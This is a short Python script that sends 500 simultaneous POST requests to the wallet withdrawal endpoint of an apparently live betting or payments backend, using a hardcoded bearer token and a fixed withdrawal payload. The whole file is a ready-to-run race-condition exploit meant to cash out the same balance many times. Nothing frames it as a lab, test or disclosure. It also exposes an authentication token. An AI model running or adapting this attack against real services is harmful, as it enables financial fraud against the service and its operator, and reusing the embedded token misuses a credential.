import asyncio
import aiohttp
import json

# Configuration
BASE_URL = "https://backendapi.ets.com/api/wallet/withdraw"
TOKEN = "eyJhbGciOiJIUzI1NiIsIncCI6IkpXVCJ9.eyJ1c2VySWQiOjE4MDk4MTgsImlhdCI6MTc5NjMyMjQ2NCwiZXhwIjoxNzk2OTI3MjY0fQ.qN7zcT1iKjObZqwcwdoQtN4L0PFHeaDuhcRVIwUNhKg"
PAYLOAD = {
    "amount": 50,
    "method": "mp",
    "phone": "0798"
}
HEADERS = {
    "Content-Type": "application/json",
    "Authorization": f"Bearer {TOKEN}"
}
NUM_REQUESTS = 500

async def send_request(session, request_id):
    """Send a single POST request."""
    try:
        async with session.post(BASE_URL, json=PAYLOAD, headers=HEADERS) as response:
            status_code = response.status
            body = await response.text()
            print(f"[Request {request_id}] HTTP {status_code} | Body: {body[:100]}") # Print first 100 chars of body
            return {"id": request_id, "status": status_code, "body": body}
    except Exception as e:
        print(f"[Request {request_id}] ERROR: {e}")
        return {"id": request_id, "status": "ERROR", "body": str(e)}

async def main():
    print(f"Starting {NUM_REQUESTS} concurrent requests...")
    
    # Create a shared session for all tasks
    async with aiohttp.ClientSession() as session:
        # Create tasks for all requests
        tasks = [send_request(session, i) for i in range(NUM_REQUESTS)]
        
        # Run all tasks concurrently
        results = await asyncio.gather(*tasks)
        
        print("\n--- Results Summary ---")
        for res in results:
            print(f"ID: {res['id']}, Status: {res['status']}")

if __name__ == "__main__":
    asyncio.run(main())
